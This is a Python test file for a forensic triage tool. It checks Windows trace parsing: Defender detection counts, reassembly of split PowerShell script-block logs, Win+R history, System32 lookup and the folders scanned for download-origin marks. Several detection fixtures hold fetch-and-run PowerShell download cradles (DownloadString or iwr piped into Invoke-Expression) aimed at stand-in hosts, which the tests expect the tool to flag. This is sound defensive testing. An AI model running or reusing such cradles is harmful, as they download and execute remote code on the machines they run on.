"""Windows records in the traces module: Defender detection counts, PowerShell
script blocks split into parts, the Win+R history time, where PowerShell is
started from, and which folders the download-origin check walks.

Changes contributed by malnwaihi (pull request #52)."""
import os
import sys
import types
import unittest
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from zbtriage.modules import traces  # noqa: E402
from zbtriage.result import EV_COMMAND  # noqa: E402
from test_traces import BAD, DEF, PSL, run  # noqa: E402


class TestDefenderCounts(unittest.TestCase):
    def test_a_detection_and_its_action_are_one_find(self):
        rows = [
            {"Id": 1117, "Time": "2026-10-18T01:02:23",
             "Data": {"Threat Name": "Trojan:Win32/Fixture", "Action Name": "Quarantine"}},
            {"Id": 1116, "Time": "2026-10-18T01:02:22",
             "Data": {"Threat Name": "Trojan:Win32/Fixture"}},
        ]
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'Trojan:Win32/Fixture' x1", lead)
        self.assertIn("Quarantine", lead)

    def test_an_action_record_alone_still_counts_once(self):
        rows = [{"Id": 1117, "Time": "2026-10-18T01:02:23",
                 "Data": {"Threat Name": "Trojan:Win32/Fixture", "Action Name": "Remove"}}]
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'Trojan:Win32/Fixture' x1", lead)

    def test_finds_whose_detection_records_rotated_out_still_count(self):
        # Three finds of A; the detection records of two have rotated out of
        # the log and only their action records remain.
        rows = [{"Id": 1117, "Time": "2026-10-18T01:0{}:01".format(n), "Data": {"Threat Name": "A"}}
                for n in range(3)]
        rows.append({"Id": 1116, "Time": "2026-10-18T01:02:00", "Data": {"Threat Name": "A"}})
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'A' x3", lead)

    def test_ranking_follows_detections_not_records(self):
        rows = []
        for n in range(2):          # two detections of A, each with its action record
            rows += [{"Id": 1117, "Time": "2026-10-18T01:0{}:01".format(n), "Data": {"Threat Name": "A"}},
                     {"Id": 1116, "Time": "2026-10-18T01:0{}:00".format(n), "Data": {"Threat Name": "A"}}]
        rows += [{"Id": 1116, "Time": "2026-10-17T01:00:0{}".format(n), "Data": {"Threat Name": "B"}}
                 for n in range(3)]  # three detections of B, no action records
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'B' x3; 'A' x2", lead)


def _part(number, total, text, block="blk-1"):
    return {"Id": 4104, "Time": "2026-10-22T18:00:0{}".format(number),
            "Data": {"p0": str(number), "p1": str(total), "p2": text, "p3": block, "p4": ""}}


class TestPowerShellParts(unittest.TestCase):
    def test_parts_go_back_in_their_numbered_order(self):
        url = "https://{}/a".format(BAD)
        rows = [_part(3, 3, "'); Invoke-Expression $c"),
                _part(1, 3, "$c = (New-Object Net.WebClient).Down"),
                _part(2, 3, "loadString('" + url)]
        r = run(events={PSL: rows})
        self.assertEqual([(h.indicator, h.evidence) for h in r.hits], [(BAD, EV_COMMAND)])
        self.assertEqual(len(r.leads), 1)
        self.assertIn("DownloadString('" + url, r.leads[0].what)

    def test_a_name_cut_across_two_parts_is_found(self):
        half = len(BAD) // 2
        rows = [_part(2, 2, BAD[half:] + "/x')"), _part(1, 2, "iwr ('https://" + BAD[:half])]
        r = run(events={PSL: rows})
        self.assertEqual([h.indicator for h in r.hits], [BAD])

    def test_a_command_cut_across_two_parts_is_a_lead(self):
        rows = [_part(2, 2, "pression (iwr 'https://ordinary.example/s')"),
                _part(1, 2, "Invoke-Ex")]
        r = run(events={PSL: rows})
        self.assertEqual(len(r.leads), 1)
        self.assertIn("downloaded and ran", r.leads[0].what)


def _fake_winreg(values, last_write):
    """A stand-in for the registry module holding one Win+R history key."""
    class Key:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

    items = list(values.items())

    def enum_value(_key, i):
        if i >= len(items):
            raise OSError("no more data")
        return items[i][0], items[i][1], 1

    return types.SimpleNamespace(HKEY_CURRENT_USER=1, OpenKey=lambda *a: Key(),
                                 EnumValue=enum_value,
                                 QueryInfoKey=lambda _key: (0, len(items), last_write))


class TestRunHistoryTime(unittest.TestCase):
    def test_a_damaged_key_time_keeps_the_history(self):
        history = {"a": "cmd\\1", "MRUList": "a"}
        for last_write in (2 ** 63 - 1, 1):    # past the year 9999; before 1970
            with patch.dict(sys.modules, {"winreg": _fake_winreg(history, last_write)}):
                values, newest, err = traces._tr_read_runmru()
            self.assertEqual((values, err), (history, ""), last_write)
            self.assertIsInstance(newest, str)

    def test_an_ordinary_key_time_is_read(self):
        ft = (13_400_000_000 * 10_000_000)       # a FILETIME in 2025
        with patch.dict(sys.modules, {"winreg": _fake_winreg({"MRUList": ""}, ft)}):
            _values, newest, _err = traces._tr_read_runmru()
        self.assertTrue(newest.startswith("202"), newest)


class TestSystemFolder(unittest.TestCase):
    """PowerShell is started from the folder Windows reports, never from a
    folder named by %SystemRoot%, which the account can set for itself."""

    @unittest.skipUnless(sys.platform == "win32", "Windows system call")
    def test_a_redirected_variable_is_not_followed(self):
        from zbtriage import localpaths
        real = localpaths.windows_system32()
        with patch.dict(os.environ, {"SystemRoot": r"C:\Users\Public\fake-windows"}):
            self.assertEqual(localpaths.windows_system32(), real)
        self.assertNotIn("fake-windows", real.lower())
        self.assertTrue(os.path.isfile(os.path.join(real, "kernel32.dll")))

    @unittest.skipUnless(sys.platform == "win32", "Windows system call")
    def test_the_variable_is_only_a_fallback_when_the_call_fails(self):
        import ctypes
        from zbtriage import localpaths
        with patch.object(ctypes.windll.kernel32, "GetSystemDirectoryW", lambda buf, size: 0), \
                patch.dict(os.environ, {"SystemRoot": r"C:\Fallback"}):
            self.assertEqual(localpaths.windows_system32(), os.path.join(r"C:\Fallback", "System32"))

    def test_both_launchers_use_it(self):
        from zbtriage import localpaths
        from zbtriage.modules import host
        system32 = localpaths.windows_system32()
        for exe, cwd in ((host._PS_EXE, host._PS_CWD), (traces._TR_PS_EXE, traces._TR_PS_CWD)):
            self.assertEqual(exe, os.path.join(system32, "WindowsPowerShell", "v1.0", "powershell.exe"))
            self.assertEqual(cwd, os.path.dirname(system32))
        self.assertEqual(host.powershell_env()["PSModulePath"],
                         os.path.join(system32, "WindowsPowerShell", "v1.0", "Modules"))


class TestDownloadOriginFolders(unittest.TestCase):
    def setUp(self):
        import tempfile
        self.tmp = tempfile.mkdtemp(prefix="zbt-motw-")
        self.profile = os.path.join(self.tmp, "profile")
        for sub in ("Downloads", "Desktop", "Documents"):
            os.makedirs(os.path.join(self.profile, sub))
        self.env = patch.dict(os.environ, {"USERPROFILE": self.profile, "OneDrive": "",
                                           "OneDriveConsumer": "", "OneDriveCommercial": ""})
        self.env.start()

    def tearDown(self):
        import shutil
        self.env.stop()
        shutil.rmtree(self.tmp, ignore_errors=True)

    def roots(self, recorded, refused=None):
        """recorded: folders Explorer records, as paths (recorded as Documents)
        or (value name, path) pairs."""
        pairs = [r if isinstance(r, tuple) else ("Personal", r) for r in recorded]
        with patch.object(traces, "_tr_shell_folders", lambda: pairs):
            return traces._tr_motw_roots(refused)

    def default(self, sub):
        return os.path.join(self.profile, sub)

    def test_defaults_come_first_and_a_moved_folder_is_added(self):
        moved = os.path.join(self.tmp, "second-drive", "Documents")
        os.makedirs(moved)
        self.assertEqual(self.roots([moved]), [self.default("Downloads"), self.default("Desktop"),
                                               self.default("Documents"), moved])

    def test_a_folder_in_its_default_place_is_walked_once(self):
        self.assertEqual(self.roots([self.default("Desktop") + os.sep]),
                         [self.default(s) for s in ("Downloads", "Desktop", "Documents")])

    def test_a_recorded_folder_inside_a_default_one_is_dropped(self):
        inner = os.path.join(self.default("Documents"), "Work")
        os.makedirs(inner)
        self.assertNotIn(inner, self.roots([inner]))

    def test_a_value_that_is_not_a_full_path_is_ignored(self):
        self.assertEqual(self.roots(["Documents", "%NOT_SET_ANYWHERE%\\Desktop"]),
                         [self.default(s) for s in ("Downloads", "Desktop", "Documents")])

    def test_missing_default_folders_fall_back_to_the_recorded_ones(self):
        import shutil
        shutil.rmtree(self.profile)
        moved = os.path.join(self.tmp, "redirected", "Desktop")
        os.makedirs(moved)
        self.assertEqual(self.roots([moved]), [moved])

    def test_a_root_inside_a_later_one_is_not_walked_twice(self):
        for sub in ("Downloads", "Desktop", "Documents"):
            with open(os.path.join(self.default(sub), "f.txt"), "w") as fh:
                fh.write("x")
        with open(os.path.join(self.profile, "top.txt"), "w") as fh:
            fh.write("x")
        roots = [self.default("Downloads"), self.default("Desktop"), self.default("Documents"),
                 self.profile]   # Documents recorded as the whole profile
        from zbtriage.result import ModuleResult
        r = ModuleResult("traces")
        with patch.object(traces, "_tr_motw_roots", lambda *_a: roots), \
                patch.object(traces, "_tr_read_zone", lambda path: None):
            traces._tr_check_motw(r, None)
        self.assertEqual(r.submetrics["motw_files_examined"], 4)


    def test_a_moved_downloads_folder_is_walked_before_desktop_and_documents(self):
        moved = os.path.join(self.tmp, "second-drive", "Downloads")
        desk = os.path.join(self.tmp, "second-drive", "Desktop")
        os.makedirs(moved)
        os.makedirs(desk)
        found = self.roots([("Desktop", desk), (traces._TR_SHELL_DOWNLOADS, moved)])
        self.assertEqual(found, [self.default("Downloads"), moved, self.default("Desktop"),
                                 self.default("Documents"), desk])

    def test_downloads_is_reached_before_the_file_cap(self):
        moved = os.path.join(self.tmp, "second-drive", "Downloads")
        os.makedirs(moved)
        for i in range(5):
            with open(os.path.join(self.default("Documents"), "doc{}.txt".format(i)), "w") as fh:
                fh.write("x")
        with open(os.path.join(moved, "setup.exe"), "w") as fh:
            fh.write("x")
        seen = []

        def zone(path):
            seen.append(os.path.basename(path))
            return None
        from zbtriage.result import ModuleResult
        r = ModuleResult("traces")
        with patch.object(traces, "_tr_shell_folders", lambda: [(traces._TR_SHELL_DOWNLOADS, moved)]), \
                patch.object(traces, "_TR_MAX_FILES", 3), patch.object(traces, "_tr_read_zone", zone):
            traces._tr_check_motw(r, None)
        self.assertIn("setup.exe", seen)
        self.assertIn("mark-of-the-web: remaining files", {c.name for c in r.checks if not c.ran})

    @unittest.skipUnless(os.name == "nt", "Windows paths")
    def test_a_recorded_network_folder_is_a_gap_not_silence(self):
        refused = []
        share = "\\\\fileserver\\home\\me\\Documents"
        downloads = "\\\\fileserver\\home\\me\\Downloads"
        found = self.roots([("Personal", share), (traces._TR_SHELL_DOWNLOADS, downloads)], refused)
        self.assertEqual(found, [self.default(s) for s in ("Downloads", "Desktop", "Documents")])
        self.assertEqual([(label, path) for label, path, _why in refused],
                         [("Downloads", downloads), ("Documents", share)])
        from zbtriage.result import ModuleResult
        r = ModuleResult("traces")
        with patch.object(traces, "_tr_shell_folders", lambda: [("Personal", share)]), \
                patch.object(traces, "_tr_read_zone", lambda path: None):
            traces._tr_check_motw(r, None)
        gaps = {c.name: c.reason for c in r.checks if not c.ran}
        self.assertIn("mark-of-the-web: not local", gaps)
        self.assertIn("Documents is kept at " + share, gaps["mark-of-the-web: not local"])
        self.assertIn("mark-of-the-web", {c.name for c in r.checks if c.ran})

    def test_a_refused_recorded_folder_is_reported_once(self):
        refused = []
        mapped = os.path.join(self.tmp, "Z-drive", "Docs")
        with patch.object(traces, "path_problem",
                          lambda p: "drive is remote or its locality is unknown" if "Z-drive" in p else ""):
            found = self.roots([mapped, mapped + os.sep], refused)
        self.assertEqual(found, [self.default(s) for s in ("Downloads", "Desktop", "Documents")])
        self.assertEqual(refused, [("Documents", mapped, "drive is remote or its locality is unknown")])

    def test_a_refused_default_folder_alone_adds_no_gap(self):
        refused = []
        with patch.object(traces, "path_problem",
                          lambda p: "symlink or reparse point was not followed" if p.endswith("Desktop") else ""):
            found = self.roots([], refused)
        self.assertEqual(found, [self.default("Downloads"), self.default("Documents")])
        self.assertEqual(refused, [])


class TestRecordedShellFolders(unittest.TestCase):
    def test_text_values_are_read_and_expanded(self):
        values = {
            traces._TR_SHELL_KEYS[0]: {"Personal": ("%ZBT_FIXTURE_HOME%\\Docs", 2),
                                       "Desktop": (b"\x00\x01", 3)},     # not text: ignored
            traces._TR_SHELL_KEYS[1]: {"{374DE290-123F-4565-9164-39C4925E467B}": ("E:\\Downloads", 1)},
        }

        class Key:
            def __init__(self, path):
                if path not in values:
                    raise FileNotFoundError(path)
                self.values = values[path]

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        def query(key, name):
            if name not in key.values:
                raise FileNotFoundError(name)
            return key.values[name]

        fake = types.SimpleNamespace(HKEY_CURRENT_USER=1, REG_SZ=1, REG_EXPAND_SZ=2,
                                     OpenKey=lambda hive, path: Key(path), QueryValueEx=query)
        with patch.dict(sys.modules, {"winreg": fake}), \
                patch.dict(os.environ, {"ZBT_FIXTURE_HOME": "D:\\Home"}):
            found = traces._tr_shell_folders()
        # %NAME% is expanded where Windows paths are (the check runs on Windows only).
        expected_docs = "D:\\Home\\Docs" if os.name == "nt" else "%ZBT_FIXTURE_HOME%\\Docs"
        self.assertEqual(found, [("Personal", expected_docs),
                                 (traces._TR_SHELL_DOWNLOADS, "E:\\Downloads")])


class TestHonestGaps(unittest.TestCase):
    """Input that was there but could not be used is reported as not checked."""

    @staticmethod
    def gaps(r):
        return {c.name: c.reason for c in r.checks if not c.ran}

    def test_a_script_missing_some_of_its_parts_is_a_gap(self):
        r = run(events={PSL: [_part(3, 3, "c"), _part(1, 3, "a")]})
        self.assertIn("powershell-history: partial scripts", self.gaps(r))
        self.assertEqual(r.submetrics["powershell_script_blocks_partial"], 1)

    def test_a_script_with_every_part_is_not_a_gap(self):
        r = run(events={PSL: [_part(2, 2, "b"), _part(1, 2, "a")]})
        self.assertNotIn("powershell-history: partial scripts", self.gaps(r))
        self.assertIn("powershell-history", [c.name for c in r.checks if c.ran])

    def test_a_win_r_entry_that_is_not_text_is_a_gap(self):
        r = run(runmru=({"a": b"\x00binary", "b": "notepad\\1", "MRUList": "ab"}, "", ""))
        self.assertIn("run-history: unreadable entries", self.gaps(r))
        self.assertEqual(r.submetrics["run_history_entries"], 1)

    def test_text_win_r_entries_are_not_a_gap(self):
        r = run(runmru=({"a": "notepad\\1", "MRUList": "a"}, "", ""))
        self.assertNotIn("run-history: unreadable entries", self.gaps(r))

    def test_a_download_record_with_an_unreadable_address_is_a_gap(self):
        import shutil
        import tempfile
        from zbtriage.result import ModuleResult
        folder = tempfile.mkdtemp(prefix="zbt-motw-")
        try:
            with open(os.path.join(folder, "file.bin"), "w") as fh:
                fh.write("x")
            r = ModuleResult("traces")
            with patch.object(traces, "_tr_motw_roots", lambda *_a: [folder]), \
                    patch.object(traces, "_tr_read_zone", lambda path: {"hosturl": "http://[::1"}):
                traces._tr_check_motw(r, None)
            self.assertIn("mark-of-the-web: unusable origin", self.gaps(r))
            self.assertIn("mark-of-the-web", [c.name for c in r.checks if c.ran])
        finally:
            shutil.rmtree(folder, ignore_errors=True)

    def test_every_new_gap_is_described(self):
        from zbtriage.contract import CHECK_CATALOGUE
        text = repr(CHECK_CATALOGUE)
        for name in ("mark-of-the-web: unusable origin", "powershell-history: partial scripts",
                     "run-history: unreadable entries"):
            self.assertIn(name, text)
